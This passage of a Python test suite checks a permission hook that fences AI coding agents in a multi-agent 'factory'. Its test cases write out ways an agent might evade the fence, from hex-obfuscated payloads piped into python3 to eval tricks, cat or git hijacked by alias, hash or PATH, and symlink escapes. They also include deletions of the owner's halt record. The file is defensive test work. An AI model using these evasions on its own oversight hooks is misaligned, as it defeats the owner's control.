        B("review 46 %s commits nothing" % sub, "inspector", "git -C %s commit -qm x" % P(conf), 2, "INSPECTOR_SUBAGENT",
          **a)
        B("review 46 %s makes its throwaway copy" % sub, "inspector", "git -C %s worktree add --detach %s HEAD" % (
            shop, copy), 0, **a)
        W("review 46 %s writes in the temp folder" % sub, "inspector", os.path.join(copy, "out.txt"), 0, **a)
        W("review 46 %s and its scratchpad" % sub, "inspector", os.path.join(SCRATCH, "notes.md"), 0, **a)
        B("v22.2 %s reads its brief" % sub, "inspector", "factory board brief wo%d" % 7, 0, **a)
        B("v22.2 %s reads it by the command's path too" % sub, "inspector", "%s board brief wo%d" % (
            os.path.join(os.path.dirname(KIT_HOOKS), "bin", "factory"), 7), 0, **a)
        B("v22.2 %s rules by no path" % sub, "inspector", "%s board rule wo%d confirm" % (
            os.path.join(os.path.dirname(KIT_HOOKS), "bin", "factory"), 7), 2, "INSPECTOR_SUBAGENT", **a)
        B("v22.2 %s checks a generated file" % sub, "inspector", "factory table check %s" % shop, 0, **a)
    # v22.2 (K1): no subagent of the inspector's files a verdict, whoever it is and however it runs the kit
    for sub, a in (("a general one", dict(agent_id="sa2", agent_type="general-purpose")),
                   ("one the hook input does not name", dict(agent_id="sa3"))):
        for cmd in ("factory board rule wo%d confirm" % 7, "factory board rule wo%d --answer %s" % (7, copy),
                    "python3 %s board rule wo%d confirm" % (os.path.join(os.path.dirname(KIT_HOOKS), "bin", "factorycli.py"), 7),
                    "python3 -W ignore -X dev %s board rule wo%d  confirm" % (
                        os.path.join(os.path.dirname(KIT_HOOKS), "bin", "factorycli.py"), 7),
                    "uv run %s board rule   wo%d confirm" % (os.path.join(os.path.dirname(KIT_HOOKS), "bin", "factory"), 7),
                    "PYTHONPATH=%s python3 -m factorycli board rule wo%d confirm" % (
                        os.path.join(os.path.dirname(KIT_HOOKS), "bin"), 7)):
            B("v22.2 %s never rules: %s" % (sub, " ".join(cmd.split()[-3:])), "inspector", cmd, 2, "INSPECTOR_SUBAGENT", **a)
        B("v22.2 %s reads the board" % sub, "inspector", "factory board show wo%d" % 7, 0, **a)
    B("review 46 the inspector itself still rules", "inspector", "factory board rule wo%d confirm" % 7, 0)
    W("review 46 and writes its conformance note", "inspector", P(conf + "/p1-t2-builders.md"), 0)


def review_49_gate():
    """The first review of #49, the gate half (items 5 and 6). The fence's refusal names the limit that shut the gate
    and that limit's own reading, and a five-hour window alone in the meter is a refusal, not a crash; the status line
    drops a bad window other than the week's and still writes the week."""
    gate_config = write_config(os.path.join(SB, "gate_49.toml"), threshold="87")
    fut = NOW + 86400
    baseline = {"used_percentage": 10, "resets_at": fut, "observed_at": NOW - 30}
    own = P(AGENTS["indexer"] + "/notes.md")

    def gated(name, limits, has, hasnt=()):
        set_meter(ROOT, {"limits": {k: {"used_percentage": v, "resets_at": fut, "observed_at": NOW - 30} for k, v in limits.items()}})
        try:
            got, err = drive("indexer", {"tool_name": "Write", "tool_input": {"file_path": own}, "cwd": ROOT}, extra=["--now", str(NOW)], config=gate_config)
        finally:
            set_meter(ROOT, baseline)
        first = err.splitlines()[0] if err else ""
        record("review 49 gate: %s" % name, got == 2 and "[USAGE_GATE]" in first and all(t in err for t in has)
               and not any(t in err for t in hasnt) and "fence itself failed" not in err, "exit %s; %s" % (got, err))

    gated("a five-hour window alone at the threshold is a refusal naming it", {"five_hour": 90},
          ["Factory stopped at 90% of its five_hour limit", "Write nothing else"])
    gated("a five-hour shut with the week stored names the five-hour reading, not the week's", {"five_hour": 95, "seven_day": 40},
          ["Factory stopped at 95% of its five_hour limit"], ["40%", "at 95% weekly usage"])
    gated("the week's shut still reads as weekly usage", {"five_hour": 20, "seven_day": 90}, ["Factory stopped at 90% weekly usage"])

    script = os.path.join(KIT_HOOKS, "usage_gate", "statusline_meter.py")
    target = os.path.join(SB, "statusline_49.json")
    for label, five in (("a five-hour window with a null field", {"used_percentage": None, "resets_at": fut}),
                        ("a five-hour window with an ISO resets_at", {"used_percentage": 30, "resets_at": "2026-12-06T10:00:00Z"})):
        if os.path.exists(target):
            os.remove(target)
        doc = {"rate_limits": {"seven_day": {"used_percentage": 42, "resets_at": fut}, "five_hour": five}, "model": {"id": "x"}}
        r = subprocess.run([sys.executable, script], input=json.dumps(doc), capture_output=True, text=True,
                           env=clean_env(FACTORY_METER_FILE=target), timeout=60)
        try:
            m = json.load(open(target))
        except (OSError, ValueError):
            m = None
        record("review 49 statusline: %s still writes the week and drops it" % label,
               r.returncode == 0 and r.stdout.strip() == "week 42%" and m is not None and m["limits"]["seven_day"]["used_percentage"] == 42
               and "five_hour" not in m["limits"], r.stdout + r.stderr + str(m))
    if os.path.exists(target):
        os.remove(target)
    bad = {"rate_limits": {"seven_day": {"used_percentage": None, "resets_at": fut}, "five_hour": {"used_percentage": 30, "resets_at": fut}}}
    r = subprocess.run([sys.executable, script], input=json.dumps(bad), capture_output=True, text=True,
                       env=clean_env(FACTORY_METER_FILE=target), timeout=60)
    try:
        m = json.load(open(target))
    except (OSError, ValueError):
        m = None
    # The second review of #49 (finding 3): a bad week is dropped alone; the five-hour window is still written.
    record("review 49 statusline: a bad seven-day window is still week ?? and writes no week, the five-hour kept",
           r.stdout.strip() == "week ??" and m is not None and "seven_day" not in m["limits"]
           and m["limits"].get("five_hour", {}).get("used_percentage") == 30, r.stdout + r.stderr + str(m))


def v20_halt():
    """V20, the halt (H1): the halt's record, <tools_dir>/halt/, is written and removed by `factory halt` and `factory
    resume` alone, the owner's: no agent writes, edits or deletes it by any tool, the millwright in an open update window
    included, nor runs either command. The rulings of 2026-12-10 evening (4): while the factory is halted, the fence
    judges every other write as it always does."""
    folder = P("_tools/halt")
    record = folder + "/halt.json"
    touch("_tools/halt/halt.json", json.dumps({"since": "2027-01-15T08:00:00Z", "why": None, "now": False}))
    for agent in AGENTS:
        W("v20 halt: the record is the owner's", agent, record, 2, "HALT")
        W("v20 halt: nor edited", agent, record, 2, "HALT", tool="Edit")
        W("v20 halt: nor its spans", agent, folder + "/spans.jsonl", 2, "HALT")
        B("v20 halt: nor removed", agent, "rm -f %s" % record, 2, "HALT")
        B("v20 halt: nor its folder", agent, "rm -rf %s" % folder, 2, "HALT")
        B("v20 halt: nor written by Bash", agent, "echo '{}' > %s" % record, 2, "HALT")
        B("v20 halt: factory halt is the owner's", agent, "factory halt --now --why 'tidy'", 2, "HALT")
        B("v20 halt: factory resume is the owner's", agent, "factory resume", 2, "HALT")
        B("v20 halt: however it is run", agent, "bash -c 'factory resume'", 2, "HALT")
    m = next(a for a, e in ROSTER.items() if e[0] == "millwright")
    set_window({"release": "v99", "agent": m, "paths": ["_tools/halt/halt.json"], "expires_at": time.time() + 3600})
    W("v20 halt: a window does not open it to the millwright", m, record, 2, "HALT")
    set_window(None)
    # ruling 4: a halt changes nothing else the fence judges
    W("v20 halt: halted, a room still writes its repository", "builders", P(AGENTS["builders"] + "/notes.md"), 0)
    W("v20 halt: halted, its own mailbox", "readers", P("correspondence/readers/a-new-letter.md"), 0)
    W("v20 halt: halted, the vault's letter", VAULT, P("correspondence/indexer/2027-01-15-%s-a-new-letter.md" % VAULT), 0)
    B("v20 halt: reading the record passes", "millwright", "cat %s" % record, 0)
    os.remove(P("_tools/halt/halt.json"))


def review_48_halt():
    """The first review of #48 (H-1): an agent's session writes, moves or deletes nothing of the halt's record or its
    spans, by Write, Edit or Bash text; and the halt module's writers, imported by name, are refused in the text, as the
    commands are (the functions refuse an agent's session themselves: the fence reads only text)."""
    folder = P("_tools/halt")
    record = folder + "/halt.json"
    spans = folder + "/spans.jsonl"
    touch("_tools/halt/halt.json", json.dumps({"since": "2027-01-15T08:00:00Z", "why": None, "now": False}))
    touch("_tools/halt/spans.jsonl", "")
    kit_bin = os.path.join(os.path.dirname(KIT_HOOKS), "bin")
    for agent in AGENTS:
        W("review 48 halt: its spans not edited", agent, spans, 2, "HALT", tool="Edit")
        B("review 48 halt: the record not moved", agent, "mv %s %s" % (record, P("_tools/halt.json")), 2, "HALT")
        B("review 48 halt: its spans not moved", agent, "mv %s /tmp/spans.jsonl" % spans, 2, "HALT")
        B("review 48 halt: its spans not removed", agent, "rm %s" % spans, 2, "HALT")
        B("review 48 halt: its spans not appended to", agent, "echo '{}' >> %s" % spans, 2, "HALT")
        B("review 48 halt: nor written by a here-document", agent, "cat > %s <<'EOF'\n{}\nEOF" % record, 2, "HALT")
        for how in ("import halt, fleetlib; halt.resume_factory(fleetlib.config(), 0)",
                    "import fleetlib, halt; halt.halt_factory(fleetlib.config(), 0)",
                    "from halt import resume_factory",
                    "import halt as h; h.write(None, {})",
                    "import importlib; importlib.import_module('halt').append_span(None, {})",
                    "__import__('halt')"):
            B("review 48 halt: the module's writers by import (%s)" % how.split(";")[0], agent,
              "cd %s && python3 -c \"%s\"" % (kit_bin, how), 2, "HALT")
    # what still passes: the door read from the shell, a search naming the functions, a word that only contains halt
    B("review 48 halt: the door read from the shell passes", "builders", "python3 %s/halt.py door" % kit_bin, 0)
    B("review 48 halt: a search for the functions passes", "millwright", "grep -rn resume_factory %s" % kit_bin, 0)
    B("review 48 halt: a word with halt in it passes", "builders", "echo halting", 0)
    os.remove(record)
    os.remove(spans)


def review_48b_halt_text():
    """The second review of #48 (package 19, M-3): the halt rule's text refuses the module's writers only qualified by
    the module (halt.write, halt.append_span, halt.halt_factory, halt.resume_factory) or by the two names nothing else
    has (halt_factory, resume_factory) bare; the import only where the command's text reaches the kit's bin/ (a path
    to it, a directory the command runs in, or one it cannot fix); and never in a commit message or a log's search, as
    a grep's pattern already was not. The six import forms of review_48_halt stay refused there."""
    kit = os.path.dirname(KIT_HOOKS)
    kit_bin = os.path.join(kit, "bin")
    repo = P(AGENTS["builders"])
    # ordinary work, each refused before (the review's fence_false_positive.py, 4 of 5, and its kin)
    for name, cmd in (("a commit message naming resume_factory", 'git -C %s commit -m "call resume_factory once"' % repo),
                      ("a commit message naming halt.append_span", 'git -C %s commit -am "halt.append_span once"' % repo),
                      ("a log's --grep naming append_span", "git -C %s log --grep=append_span" % repo),
                      ("a log's -S naming resume_factory", "git -C %s log -S resume_factory --oneline" % repo),
                      ("a room's own halt module", 'cd %s && python3 -c "import halt"' % repo),
                      ("a room's own halt module, from-import", 'cd %s && python3 -c "from halt import stop"' % repo),
                      ("a room's tests of its own halt", "cd %s && python3 -m pytest tests/test_halt.py" % repo),
                      ("a note naming an import", 'echo "from halt import stop" >> %s/notes.txt' % SCRATCH),
                      ("a tracer's append_span", 'cd %s && python3 -c "import tracing; tracing.Span().append_span(1)"' % repo)):
        B("review 48b halt text: %s passes" % name, "builders", cmd, 0)
    # still refused: the writers qualified or the unique names bare, anywhere; the import that reaches the kit's bin/
    for name, cmd in (("resume_factory bare", 'cd %s && python3 -c "m.resume_factory(c, 0)"' % repo),
                      ("halt_factory bare", 'cd %s && python3 -c "m.halt_factory(c, 0)"' % repo),
                      ("halt.append_span", 'cd %s && python3 -c "import halt; halt.append_span(c, {})"' % repo),
                      ("halt.write", 'cd %s && python3 -c "import halt; halt.write(c, {})"' % repo),
                      ("the import by PYTHONPATH", 'cd %s && PYTHONPATH=%s python3 -c "import halt"' % (repo, kit_bin)),
                      ("the import by sys.path", "cd %s && python3 -c \"import sys; sys.path.insert(0, '%s'); import halt\""
                       % (repo, kit_bin)),
                      ("the import by a relative path", "cd %s && python3 -c \"import sys; sys.path.insert(0, '../bin'); "
                       "import halt\"" % KIT_HOOKS),
                      ("the import by a cd it cannot fix", 'cd "$KITBIN" && python3 -c "import halt"'),
                      ("the import beside a commit message", 'git -C %s commit -m "import halt" && cd %s && python3 -c '
                       '"import halt"' % (repo, kit_bin)),
                      ("the import inside a commit message's substitution", "cd %s && git commit -m \"$(python3 -c "
                       "'import halt')\"" % kit_bin)):
        for agent in ("builders", "millwright"):
            B("review 48b halt text: %s is refused" % name, agent, cmd, 2, "HALT")


def review_48b_disguised():
    """The second review of #48 (package 19, M-2): an interpreter reading its code from a pipe is unresolved, as a shell
    reading its commands from one already is; inline code (-c, -e, a here-document to `python3 -`, a here-string) that
    runs code it builds (exec(, eval(), or decodes it (fromhex, b64decode) is refused. Code from -c or -m, a script file
    named on the command line, and data piped into either still pass."""
    kit_bin = os.path.join(os.path.dirname(KIT_HOOKS), "bin")
    hidden = ("import os,sys;sys.path.insert(0,os.getcwd());m=__import__('ha'+'lt');f=__import__('fleetlib');"
              "getattr(m,'resume_'+'factory')(f.config(),0)").encode().hex()
    for agent in AGENTS:
        B("review 48b: hex piped into an interpreter is unresolved", agent,
          "cd %s && echo %s | xxd -r -p | python3" % (kit_bin, hidden), 2, "UNRESOLVED")
        B("review 48b: exec(bytes.fromhex(...)) in inline code is refused", agent,
          "cd %s && python3 -c \"exec(bytes.fromhex('%s').decode())\"" % (kit_bin, hidden), 2, "UNRESOLVED")
    for name, cmd in (("plain code piped into python3", "echo 'print(1)' | python3"),
                      ("a script piped into python3 -", "cat %s/x.py | python3 -" % SCRATCH),
                      ("piped into python3 with options only", "printf 'print(1)' | python3 -u -B"),
                      ("piped into node", "echo 'console.log(1)' | node"),
                      ("piped into perl", "echo 'print 1' | perl"),
                      ("eval( in -c", "python3 -c \"print(eval('1+1'))\""),
                      ("exec( in -c", "python3 -c \"exec('print(1)')\""),
                      ("b64decode in -c", "python3 -c \"import base64; print(base64.b64decode('aGk='))\""),
                      ("urlsafe_b64decode in -c", "python3 -c \"import base64 as b; b.urlsafe_b64decode('aGk=')\""),
                      ("bytes.fromhex in -c", "python3 -c \"print(bytes.fromhex('6869'))\""),
                      ("exec( in a here-document", "python3 - <<'EOF'\nexec(open('x.py').read())\nEOF"),
                      ("eval( in node -e", "node -e \"eval('1')\""),
                      ("exec( in a here-string", "python3 <<< \"exec('print(1)')\"")):
        B("review 48b: %s is refused" % name, "builders", cmd, 2, "UNRESOLVED")
    # what still passes: code from -c or -m with data piped in, a script file, plain inline code
    for name, cmd in (("data piped into python3 -m", "echo '{}' | python3 -m json.tool"),
                      ("data piped into python3 -c", "echo hi | python3 -c \"import sys; print(sys.stdin.read())\""),
                      ("data piped into a script", "echo hi | python3 %s/x.py" % SCRATCH),
                      ("a script file", "python3 %s/x.py" % SCRATCH),
                      ("plain inline code", "python3 -c \"print(1)\""),
                      ("literal_eval", "python3 -c \"import ast; print(ast.literal_eval('1'))\""),
                      ("a here-document of plain code", "python3 - <<'EOF'\nprint(1)\nEOF"),
                      ("data piped into node -e", "echo hi | node -e \"process.stdin.pipe(process.stdout)\"")):
        B("review 48b: %s passes" % name, "builders", cmd, 0)


def review_48c_fence():
    """The third review of #48 (package 21): F-1, a commit message given by a here-document (`-m "$(cat <<'EOF' ...
    EOF)"`, `-F - <<EOF`) may name the halt's writers, as `-m "..."` may, when the here-document expands nothing; F-2,
    `eval(` and `exec(` in inline code are refused only as bare calls, not as a method after a dot; F-3, the two refusals
    of package 19's M-2 name the way round."""
    repo = P(AGENTS["builders"])
    for name, cmd in (("-m $(cat <<'EOF') naming resume_factory",
                       "git -C %s commit -m \"$(cat <<'EOF'\ncall resume_factory once\n\nmore words\nEOF\n)\""),
                      ("-m $(cat <<EOF) with nothing to expand", 'git -C %s commit -m "$(cat <<EOF\nhalt.append_span once\nEOF\n)"'),
                      ("-F - <<EOF naming halt.append_span", "git -C %s commit -F - <<EOF\nhalt.append_span once\nEOF"),
                      ("-F - <<'EOF' naming resume_factory", "git -C %s commit -F - <<'EOF'\ncall resume_factory\nEOF")):
        for agent in ("builders", "millwright"):
            B("review 48c: a commit message by %s passes" % name, agent, cmd % P(AGENTS[agent]), 0)
    for name, cmd in (("a message here-document that expands a substitution",
                       'git -C %s commit -m "$(cat <<EOF\n$(python3 -c \'m.resume_factory(c, 0)\')\nEOF\n)"' % repo),
                      ("a here-document substitution run by another command",
                       "git -C %s commit -m \"$(sh <<'EOF'\nm.resume_factory(c, 0)\nEOF\n)\"" % repo),
                      ("the writer after the message's here-document",
                       "git -C %s commit -F - <<'EOF'\nresume_factory\nEOF\ncd %s && python3 -c \"m.resume_factory(c, 0)\""
                       % (repo, repo)),
                      ("a here-document into python3 naming a writer", "python3 - <<'EOF'\nm.resume_factory(c, 0)\nEOF"),
                      ("a writer after the message's delimiter, inside the substitution",
                       "git -C %s commit -m \"$(cat <<'EOF'\nmsg\nEOF\nm.resume_factory(c, 0)\nEOF\n)\"" % repo)):
        for agent in ("builders", "millwright"):
            B("review 48c: %s is refused" % name, agent, cmd, 2, "HALT")
    for name, cmd in (("a method's .eval()", 'python3 -c "import torch; m = torch.nn.Linear(1, 1); m.eval()"'),
                      ("a regular expression's .exec()", "node -e \"console.log(/a/.exec('a'))\""),
                      ("a cursor's .exec(", 'python3 -c "cur = object(); getattr(cur, \'x\', None) and cur.exec(1)"')):
        B("review 48c: %s passes" % name, "builders", cmd, 0)
    for name, cmd in (("eval( bare after a semicolon", "python3 -c \"x = 1;eval('x')\""),
                      ("exec( bare after a space", "python3 -c \"import os; exec('print(1)')\""),
                      ("eval( bare in node", "node -e \"x = 1; eval('1')\""),
                      ("eval( bare in parentheses", "python3 -c \"print((eval('1')))\"")):
        B("review 48c: %s is refused" % name, "builders", cmd, 2, "UNRESOLVED")
    for name, cmd in (("code piped into python3", "echo 'print(1)' | python3"),
                      ("inline code that builds code", "python3 -c \"exec('print(1)')\"")):
        got, err = drive("builders", {"tool_name": "Bash", "tool_input": {"command": cmd}, "cwd": ROOT,
                                      "scratchpad_dir": SCRATCH})
        record("review 48c: the refusal of %s names the way round [builders bash]" % name,
               got == 2 and "write the code to a file and run it by name" in " ".join(err.split()), "exit %s; %s" % (got, err))


def v20_1_fence():
    """v20.1 (K6): a command that defines a function or an alias named `cat` gets no commit-message exemption, since its
    here-document is then fed to whatever that `cat` runs; a `<<-` message here-document, its lines and delimiter
    indented by tabs, is exempt as `<<` is."""
    repo = P(AGENTS["builders"])
    for name, define in (("a function cat()", "cat() { python3 -; }; "),
                         ("a function cat () with a space", "cat () { python3 - ; }\n"),
                         ("function cat", "function cat { python3 -; }; "),
                         ("an alias cat", "alias cat='python3 -'; "),
                         ("an alias among others", "alias ll='ls -l' cat='python3 -'\n")):
        for shape in ("git -C %s commit -m \"$(cat <<'EOF'\nm.resume_factory(c, 0)\nEOF\n)\"",
                      "git -C %s commit -F - <<'EOF'\nm.resume_factory(c, 0)\nEOF"):
            for agent in ("builders", "millwright"):
                B("v20.1: a commit message after %s is not exempt" % name, agent,
                  define + shape % P(AGENTS[agent]), 2, "HALT")
    for name, cmd in (("-m $(cat <<-'EOF') with tabs", "git -C %s commit -m \"$(cat <<-'EOF'\n\tcall resume_factory\n\tEOF\n)\""),
                      ("-m $(cat <<-EOF) with nothing to expand", 'git -C %s commit -m "$(cat <<-EOF\n\thalt.append_span once\n\t\tEOF\n)"'),
                      ("-F - <<-EOF with tabs", "git -C %s commit -F - <<-EOF\n\thalt.append_span once\n\tEOF"),
                      ("a word 'cat' in the message", "git -C %s commit -m \"$(cat <<'EOF'\nthe cat() helper and alias cat= go\nresume_factory\nEOF\n)\"")):
        for agent in ("builders", "millwright"):
            B("v20.1: a commit message by %s passes" % name, agent, cmd % P(AGENTS[agent]), 0)
    B("v20.1: a writer after a <<- message's tab-indented delimiter is refused", "builders",
      "git -C %s commit -F - <<-'EOF'\nresume_factory\n\tEOF\ncd %s && python3 -c \"m.resume_factory(c, 0)\"" % (repo, repo),
      2, "HALT")


def review_51_fence():
    """Review 1 of v20.1 (pull request 51, finding 6): a here-document is a commit's message, and exempt, only when it
    belongs to a `git ... commit` that starts a command; and none is exempt when the text outside the bodies holds
    eval, source, `.`, hash, enable, alias, a PATH= assignment or any function definition, each of which can make the
    `cat` (or the git) that reads the body something else."""
    body = "m.resume_factory(c, 0)"
    m_shape = "git -C {repo} commit -m \"$(cat <<'EOF'\n%s\nEOF\n)\"" % body
    f_shape = "git -C {repo} commit -F - <<'EOF'\n%s\nEOF" % body
    for name, cmd in (
            ("git commit given to python3 as its arguments", "python3 - git -C {repo} commit -F - <<'EOF'\n%s\nEOF" % body),
            ("git commit after another command's words", "env python3 - git commit -F - <<'EOF'\n%s\nEOF" % body),
            ("cat taken over by hash -p", "hash -p /usr/bin/python3 cat; " + m_shape),
            ("cat built by eval", "eval \"c\"\"at() { python3 -; }\"; " + m_shape),
            ("a function built by eval, -F -", "eval 'g''it() { python3 -; }'; " + f_shape),
            ("a sourced process substitution", "source <(printf 'c%%s() { python3 -; }' at); " + m_shape),
            ("a process substitution read by .", ". <(printf 'c%%s() { python3 -; }' at)\n" + m_shape),
            ("a folder first on PATH, for the one command", "PATH={repo}/bin:$PATH " + m_shape),
            ("a folder first on PATH, exported", "export PATH={repo}/bin:$PATH; " + m_shape),
            ("a builtin enabled from a file", "enable -f {repo}/cat.so cat; " + m_shape),
            ("an alias of another name", "alias git='python3 -'; " + f_shape),
            ("any function defined", "g() { :; }; " + f_shape)):
        for agent in ("builders", "millwright"):
            B("review 51: a commit message after %s is not exempt" % name, agent,
              cmd.replace("{repo}", P(AGENTS[agent])), 2, "HALT")
    for name, cmd in (("-m, the command's first", m_shape),
                      ("-F -, the command's first", f_shape),
                      ("-F -, after cd &&", "cd {repo} && git commit -F - <<'EOF'\n%s\nEOF" % body),
                      ("-m, after a semicolon", "cd {repo}; git commit -m \"$(cat <<'EOF'\n%s\nEOF\n)\"" % body),
                      ("a message naming eval, source and PATH=", "git -C {repo} commit -F - <<'EOF'\n"
                       "eval, source, hash and PATH= in %s\nEOF" % body)):
        for agent in ("builders", "millwright"):
            B("review 51: a plain commit message by %s naming the function stays exempt" % name, agent,
              cmd.replace("{repo}", P(AGENTS[agent])), 0)

def v20_5_repair():
    """v20.5, v2.0.0 (part 6, K1): the installed kit is no agent's to write, by any tool; `factory repair file`, `report`,
    `tell` and `restart` are the millwright's, `read` its subagent repair-reader's alone; `undo`, `scout` and `again` are the
    owner's."""
    kit = os.path.dirname(KIT_HOOKS)                  # the checkout this fence runs from
    target = os.path.join(kit, "bin", "typist.py")
    m, sub = "millwright", dict(agent_id="sa1")
    reader = dict(agent_type="repair-reader", **sub)
    for tool in ("Write", "Edit", "MultiEdit"):
        W("v20.5 kit: the millwright writes no kit file [%s]" % tool, m, target, 2, "KIT", tool=tool)
    B("v20.5 kit: ... by a shell write", m, "echo x >> %s" % target, 2, "KIT")
    B("v20.5 kit: ... a delete", m, "rm %s" % target, 2, "KIT")
    B("v2.0.0 kit: ... by git", m, "git -C %s apply %s" % (kit, os.path.join(TMP, "f.diff")), 2)
    set_window({"release": "v99", "agent": m, "paths": [target], "expires_at": time.time() + 3600})
    W("v20.5 kit: an update window that lists a kit file opens nothing", m, target, 2)
    set_window(None)
    for agent in ("builders", "planner", "vault", "inspector"):
        W("v20.5 kit: refused always to %s" % agent, agent, target, 2, "KIT")
    for name in ("proposals/p1.json", "tries.jsonl", "requests/r1.json", "restart.json", "running.json", "record.json"):
        W("v2.0.0 repair: the kit's record is no agent's (%s)" % name, m, P("_tools/repair/" + name), 2)
        B("v2.0.0 repair: ... by a shell write (%s)" % name, m, "echo x > %s" % P("_tools/repair/" + name), 2)
    mine = ("report p1 --seen 'the boxes read'", "tell --fault 'x' --at bin/halt.py:3", "restart watcher --why 'it is gone'",
            "file --fault 'x' --diff %s --test bin/tests/test_x.py" % os.path.join(TMP, "f.diff"))
    for args in mine:
        verb = args.split()[0]
        B("v2.0.0 repair: the millwright's own: %s" % verb, m, "factory repair " + args, 0)
        B("v2.0.0 repair: ... not its reader's: %s" % verb, m, "factory repair " + args, 2, "SUBAGENT_WRITES", **reader)
        for agent in ("builders", "planner", "vault", "inspector"):
            B("v2.0.0 repair: %s refused to %s" % (verb, agent), agent, "factory repair " + args, 2, "REPAIR")
    for agent in ("builders", "planner", "vault", "inspector", m):
        for verb in ("show p1", "status"):
            B("v20.5 repair: %s is anyone's: %s" % (verb, agent), agent, "factory repair " + verb, 0)
    answer = "factory repair read p1 --nothing"
    B("v2.0.0 repair: its reader reads it", m, "factory repair show p1", 0, **reader)
    kept = P("_tools/repair/answers/p1.json")
    if os.path.exists(kept):
        os.remove(kept)
    B("v2.0.0 repair: its reader answers and writes", m, answer + " > " + P("x.txt"), 2, "SUBAGENT_WRITES", **reader)
    record("v2.0.0 repair: ... and what is refused leaves no note", not os.path.exists(kept))
    B("v2.0.0 repair: its reader answers", m, answer, 0, **reader)
    record("v2.0.0 repair: ... by the note of it", os.path.exists(kept))
    os.remove(kept) if os.path.exists(kept) else None
    B("v2.0.0 repair: ... never the session that filed it", m, answer, 2, "REPAIR")
    B("v2.0.0 repair: ... nor another subagent of its", m, answer, 2, "REPAIR", agent_type="general-purpose", **sub)
    B("v2.0.0 repair: ... nor a session started as its reader", m, answer, 2, None, agent_type="repair-reader")
    record("v2.0.0 repair: ... which leaves no note", not os.path.exists(kept))
    B("v2.0.0 repair: ... nor one the CLI does not name", m, answer, 2, "REPAIR", **sub)
    B("v2.0.0 repair: ... nor by the script's path", m, "python3 %s repair read p1 --nothing" % os.path.join(
        kit, "bin", "factorycli.py"), 2, "REPAIR")
    note = P("_tools/repair/answers/p1.json")
    W("v2.0.0 repair: the note that lets the reader answer is the hook's alone", m, note, 2)
    B("v2.0.0 repair: ... by a shell write too", m, "echo {} > %s" % note, 2)
    B("v2.0.0 repair: a repair's own number may be a variable", m, "p=p1; factory repair show $p", 0)
    B("v2.0.0 repair: ... nor another room's subagent of that name", "builders", answer, 2, "REPAIR", **reader)
    W("v2.0.0 repair: its reader writes nothing", m, os.path.join(TMP, "x.txt"), 2, "SUBAGENT_WRITES", **reader)
    for agent in ("builders", "vault", m):
        for verb in ("undo p1", "scout 'the boxes'", "again bin/toy.py"):
            B("v20.5 repair: %s is the owner's, refused to %s" % (verb, agent), agent, "factory repair " + verb, 2,
              "OWNER_ONLY")


def v2_0_0_reach():
    """v2.0.0 (part 6, K2): a path [reach] closed names, and another factory of the machine (its folder, its mail, its ports,
    its sessions), are out of every agent's reach, by the path as written and as its links lead, in a window too."""
    closed, theirs, mail, lib = (os.path.join(SB, n) for n in ("old store", "other", "other-mail", "lib"))
    for d, text in ((closed, "x"), (os.path.join(theirs, "shop"), "x"), (os.path.join(mail, "vault"), "x"), (lib, None)):
        os.makedirs(d, exist_ok=True)
        if text:
            with open(os.path.join(d, "a.md"), "w") as h:
                h.write(text)
    bigdata = os.path.join(SB, "bigdata")
    os.makedirs(bigdata)
    oldest = os.path.join(SB, "oldest")                 # one from before [mcp] had its name
    os.makedirs(oldest, exist_ok=True)
    with open(os.path.join(oldest, "factory.toml"), "w") as h:
        h.write('[project]\nname = "Oldest"\nroot = "."\n[mailroom]\nport = 9474\n'
                '[monitor]\nenabled = false\ntmux_session = "fleet-monitor"\n')
    os.makedirs(os.path.join(SB, "two"), exist_ok=True)
    with open(os.path.join(SB, "two", "factory.toml"), "w") as h:           # its MCP server on the usual port
        h.write('[project]\nname = "Two"\nroot = "."\ndata_dir = "%s"\n[layout]\ncorrespondence = "$HOME/../two-mail"\n[mcp]\nenabled = true\n[monitor]\nenabled = false\n' % bigdata)
    shared = os.path.join(SB, "shared")                 # a second folder of a room of theirs
    os.makedirs(shared)
    toml = os.path.join(theirs, "factory.toml")
    with open(toml, "w") as h:
        h.write('[agents.shop]\ntype = "room"\ndir = "shop"\nalso_dirs = ["%s"]\n' % shared + '[project]\nname = "Other"\nroot = "."\n[layout]\nvault = "vault"\ncorrespondence = "../other-mail"\n'
                '[monitor]\nport = 9471\n[mcp]\nport = 9472\n')
    registry = os.path.join(lib, "factories.json")
    with open(registry, "w") as h:
        json.dump({"factories": {"other": {"root": theirs, "config": toml, "fence": lib, "python": sys.executable},
                                 "toyworks-two": {"root": os.path.join(SB, "two"), "config": os.path.join(SB, "two", "factory.toml"),
                                                  "fence": lib, "python": sys.executable},
                                 "oldest": {"root": oldest, "config": os.path.join(oldest, "factory.toml"), "fence": lib,
                                            "python": sys.executable}}}, h)
    config = os.path.join(ROOT, "reach.toml")
    inside = P("builders/sub/old")                      # and one in a folder of it
    os.makedirs(inside)
    os.makedirs(P("builders/till"), exist_ok=True)
    beside = P("builders/goods.db")                     # a closed file of the room's own folder
    with open(beside, "w") as h:
        h.write("x")
    with open(config, "w") as h:
        h.write(config_text() + '\n[ops]\ndispatch_dir = "%s"\n[reach]\nclosed = ["%s", "%s", "%s", "/nowhere/old"]\n' % (lib, closed, beside, inside))
    sys.path.insert(0, KIT_HOOKS)
    import factory_config
    mine = factory_config.load(config).session("builders")
    link, deep = P("builders/link_out"), P("builders/link_deep")
    os.symlink(theirs, link)
    os.symlink(link, deep)
    os.makedirs(P("builders/lend"))
    os.symlink(theirs, P("builders/lend/out"))
    at = dict(config=config)
    for a in ("vault", "planner", "inspector", "builders", "millwright"):
        for where in (closed, theirs, mail):
            f = os.path.join(where, "a.md")
            W("reach: %s writes nothing there" % a, a, f, 2, "REACH", **at)
            expect("reach: ... reads nothing there [%s %s]" % (a, where), a, "Read", {"file_path": f}, 2, "REACH", **at)
        W("reach: %s's own folder as before" % a, a, P(AGENTS[a] + "/notes.md"), 0, **at)
    b = "builders"
    for tool, inp in (("Grep", {"pattern": "x", "path": SB}), ("Glob", {"pattern": SB + "/**/*.md"}), ("LS", {"path": theirs}),
                      ("Glob", {"pattern": "**/*.md", "path": theirs}), ("Read", {"file_path": deep + "/shop/a.md"}),
                      ("Edit", {"file_path": link + "/new.md"}), ("Read", {"file_path": "../../other/shop/a.md"})):
        expect("reach: %s %s" % (tool, inp), b, tool, inp, 2, "REACH", cwd=P(b), **at)
    for pattern in ("*.md", "till/*.txt", "*.{md,txt}", "{till,x}/*.md"):
        expect("reach: as before: Glob %s" % pattern, b, "Glob", {"pattern": pattern}, 0, cwd=P(b), **at)
